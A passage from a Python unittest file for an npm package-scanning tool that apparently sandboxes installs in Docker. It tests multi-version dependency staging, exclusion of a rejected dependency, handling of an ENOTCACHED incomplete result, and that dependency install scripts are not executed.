            ("dep-b", "1.0.0", "https://registry.npmjs.org/dep-b/-/dep-b-1.0.0.tgz", dep_b_tgz),
            ("dep-bad", "1.0.0", "https://registry.npmjs.org/dep-bad/-/dep-bad-1.0.0.tgz", dep_bad_tgz),
        ):
            packuments[name] = json.dumps({
                "name": name,
                "time": {ver: "2020-01-01T00:00:00Z"},
                "versions": {ver: {"_npmUser": {"name": "trusted"}, "dist": {"tarball": url, "integrity": sri(raw)}}},
            }).encode()
        packuments["ms"] = json.dumps({
            "name": "ms",
            "time": {"2.0.0": "2018-01-01T00:00:00Z", "2.1.3": "2020-01-01T00:00:00Z"},
            "versions": {
                "2.0.0": {"_npmUser": {"name": "trusted"}, "dist": {"tarball": "https://registry.npmjs.org/ms/-/ms-2.0.0.tgz", "integrity": sri(ms_200_tgz)}},
                "2.1.3": {"_npmUser": {"name": "trusted"}, "dist": {"tarball": "https://registry.npmjs.org/ms/-/ms-2.1.3.tgz", "integrity": sri(ms_213_tgz)}},
            },
        }).encode()

        def fake_get(url: str, *, headers=None, max_bytes=0):
            if url in tarballs:
                return tarballs[url]
            return packuments[url.rsplit("/", 1)[-1]]

        captured: dict[str, Any] = {}

        def fake_sbx_stage(pkg, static_findings, next_finding_id, *, no_sandbox=False, archive_path=None, docker_available=None, timeout_s=120, dep_archives=None):
            if pkg["id"] == "npm:app-multi@1.0.0":
                captured["dep_archives"] = list(dep_archives or [])
                captured["dep_layout"] = list(pkg.get("_dep_layout") or [])
                with tempfile.TemporaryDirectory() as stmp:
                    staged_nm = Path(stmp) / "staged_nm"
                    staged, rejected = _stage_npm_node_modules_layout(captured["dep_layout"], staged_nm, Path(stmp) / "scratch")
                    captured["staged_count"] = len(staged)
                    captured["rejected_count"] = len(rejected)
                    captured["ms_root_ver"] = json.loads((staged_nm / "ms" / "package.json").read_text())["version"]
                    captured["ms_nested_ver"] = json.loads((staged_nm / "dep-a" / "node_modules" / "ms" / "package.json").read_text())["version"]
            pkg["sandboxed"] = True
            return {
                "package_id": pkg["id"],
                "image": "pkgcage/node-sandbox:latest",
                "phase": f"install + import {pkg['name']}",
                "status": "completed",
                "duration_ms": 50,
                "limits": {},
                "events": [],
            }, [], [], []

        with tempfile.TemporaryDirectory() as tmp:
            with patch("app.fetcher._http_get_bytes", side_effect=fake_get), \
                 patch("app.pipeline.probe_docker", return_value={"available": True, "mode": "docker_ready"}), \
                 patch("app.pipeline.cleanup_orphan_containers"), \
                 patch("app.pipeline.run_sandbox_stage", side_effect=fake_sbx_stage):
                rep = run_scan_pipeline(
                    filename="package-lock.json",
                    content=json.dumps(lock),
                    policy={"threshold": "high", "private_name_patterns": [], "allow_incomplete": False, "allowlist": []},
                    live_fetch=True,
                    offline=False,
                    cache_dir=Path(tmp) / "cache",
                )

        dep_names = sorted(Path(p).name for p in captured["dep_archives"])
        self.assertTrue(any("ms_2.0.0" in n for n in dep_names), dep_names)
        self.assertTrue(any("ms_2.1.3" in n for n in dep_names), dep_names)
        self.assertFalse(any("dep-bad" in n for n in dep_names), dep_names)
        self.assertEqual(captured["ms_root_ver"], "2.1.3")
        self.assertEqual(captured["ms_nested_ver"], "2.0.0")
        self.assertEqual(captured["rejected_count"], 0)
        self.assertGreaterEqual(captured["staged_count"], 4)
        self.assertEqual(validate_report_schema(rep), [])
        for p_out in rep["packages"]:
            self.assertNotIn("_dep_layout", p_out)

    def test_single_version_fallback_and_missing_deps_enotcached_incomplete(self) -> None:
        recorded_cmds: list[list[str]] = []

        class _Done:
            returncode = 0
            stdout = "10.99.0.2\nsink_ready\n"
            stderr = ""

        class _FailProc:
            returncode = 1
            stdout = io.StringIO("npm error code ENOTCACHED\nnpm error request to https://registry.npmjs.org/accepts failed\n")
            stderr = io.StringIO('10 12:00:00.001 execve("/usr/local/bin/npm", ["npm", "install"], 0x0) = 0\n')
            def wait(self, timeout=None): return 1

        def fake_run(cmd, **kwargs):
            recorded_cmds.append(list(cmd))
            return _Done()

        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp)
            app_tgz = p / "express.tgz"
            dep_tgz = p / "lodash.tgz"
            app_tgz.write_bytes(_make_tgz({"package/package.json": b'{"name":"express","version":"4.21.2"}'}))
            dep_tgz.write_bytes(_make_tgz({"package/package.json": b'{"name":"lodash","version":"4.17.21"}'}))
            pkg = {"id": "npm:express@4.21.2", "ecosystem": "npm", "name": "express", "version": "4.21.2"}

            with patch("app.sandbox_sim.shutil.which", return_value="docker"), \
                 patch("app.sandbox_sim.subprocess.run", side_effect=fake_run), \
                 patch("app.sandbox_sim.subprocess.Popen", return_value=_FailProc()):
                run, _, _, _ = run_docker_sandbox(pkg, app_tgz, lambda: "F-001", dep_archives=[dep_tgz])

        self.assertIsNotNone(run)
        self.assertEqual(pkg["analysis_status"], "incomplete")
        self.assertIn("ENOTCACHED", pkg["incomplete_reason"])
        # Legacy single-version fallback stages dep_tgz in /work/deps without _dep_layout
        self.assertTrue(any(c[:2] == ["docker", "cp"] and len(c) > 3 and c[3].endswith(":/work/deps") for c in recorded_cmds))

    def test_real_docker_multi_version_npm_isolated(self) -> None:
        from app.sandbox_sim import probe_docker

        info = probe_docker()
        if not info.get("available"):
            self.skipTest(f"Docker sandbox images unavailable: {info.get('detail')}")

        def _make_raw(files: dict[str, bytes]) -> bytes:
            return _make_tgz(files)

        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp)
            app_p = p / "npm_app-multi_1.0.0.tgz"
            dep_a_p = p / "npm_dep-a_1.0.0.tgz"
            dep_b_p = p / "npm_dep-b_1.0.0.tgz"
            ms_200_p = p / "npm_ms_2.0.0.tgz"
            ms_213_p = p / "npm_ms_2.1.3.tgz"

            app_p.write_bytes(_make_raw({
                "package/package.json": json.dumps({
                    "name": "app-multi",
                    "version": "1.0.0",
                    "main": "index.js",
                    "dependencies": {"dep-a": "1.0.0", "dep-b": "1.0.0"},
                }).encode(),
                "package/index.js": b'const r = require("dep-a") + ":" + require("dep-b"); if (r !== "200:213") throw new Error("wrong:" + r); module.exports = r;\n',
            }))
            dep_a_p.write_bytes(_make_raw({
                "package/package.json": json.dumps({"name": "dep-a", "version": "1.0.0", "dependencies": {"ms": "2.0.0"}}).encode(),
                "package/index.js": b'module.exports = require("ms");\n',
            }))
            dep_b_p.write_bytes(_make_raw({
                "package/package.json": json.dumps({"name": "dep-b", "version": "1.0.0", "dependencies": {"ms": "2.1.3"}}).encode(),
                "package/index.js": b'module.exports = require("ms");\n',
            }))
            # Dependency preinstall exit 42 proves dependency scripts are NOT executed (--ignore-scripts semantics)
            ms_200_p.write_bytes(_make_raw({
                "package/package.json": json.dumps({
                    "name": "ms",
                    "version": "2.0.0",
                    "scripts": {"preinstall": "node -e 'process.exit(42)'"},
                }).encode(),
                "package/index.js": b'module.exports = "200";\n',
            }))
            ms_213_p.write_bytes(_make_raw({
                "package/package.json": json.dumps({"name": "ms", "version": "2.1.3"}).encode(),
                "package/index.js": b'module.exports = "213";\n',
            }))

            pkg = {
                "id": "npm:app-multi@1.0.0",
                "ecosystem": "npm",
                "name": "app-multi",
                "version": "1.0.0",
                "analysis_status": "complete",
                "_dep_layout": [
                    (dep_a_p, "node_modules/dep-a"),
                    (ms_200_p, "node_modules/dep-a/node_modules/ms"),
                    (dep_b_p, "node_modules/dep-b"),
                    (ms_213_p, "node_modules/ms"),
                ],
            }
            run, findings, _, sink_events = run_docker_sandbox(
                pkg,
                app_p,
                lambda: "F-001",
                dep_archives=[dep_a_p, ms_200_p, dep_b_p, ms_213_p],
            )

        self.assertIsNotNone(run)
        self.assertEqual(run["status"], "completed")
        self.assertEqual(pkg.get("analysis_status"), "complete", pkg.get("incomplete_reason"))
        self.assertTrue(pkg.get("sandboxed"))
        self.assertEqual(sink_events, [])
        self.assertFalse(any(f.get("signal_key") == "canary_leak" for f in findings))


if __name__ == "__main__":
    unittest.main()
